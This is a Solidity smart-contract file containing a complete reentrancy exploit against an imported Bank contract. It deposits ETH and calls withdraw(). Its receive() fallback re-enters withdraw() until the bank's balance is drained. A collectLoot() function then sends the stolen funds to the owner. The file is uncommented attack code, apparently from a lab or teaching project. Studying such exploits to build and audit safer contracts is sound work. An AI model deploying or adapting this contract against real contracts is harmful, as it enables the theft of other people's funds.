// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "./Bank.sol";

contract Reentrancy {
    Bank public targetBank;
    address public owner;

    constructor(address _bankAddress) {
        targetBank = Bank(_bankAddress);
        owner = msg.sender;
    }

    function attack() external payable {
        require(msg.value > 0, "Must send ETH");

        targetBank.deposit{value: msg.value}();

        targetBank.withdraw();
    }

    receive() external payable {
        if (address(targetBank).balance > 0) {
            targetBank.withdraw();
        }
    }

    function collectLoot() external {
        require(msg.sender == owner, "Not owner");
        (bool sent, ) = owner.call{value: address(this).balance}("");
        require(sent, "Send failed");
    }

    function getBalance() external view returns (uint256) {
        return address(this).balance;
    }

    function Deposit(address _bankAddress) external payable {
        Bank(_bankAddress).deposit{value: msg.value}();
    }
}
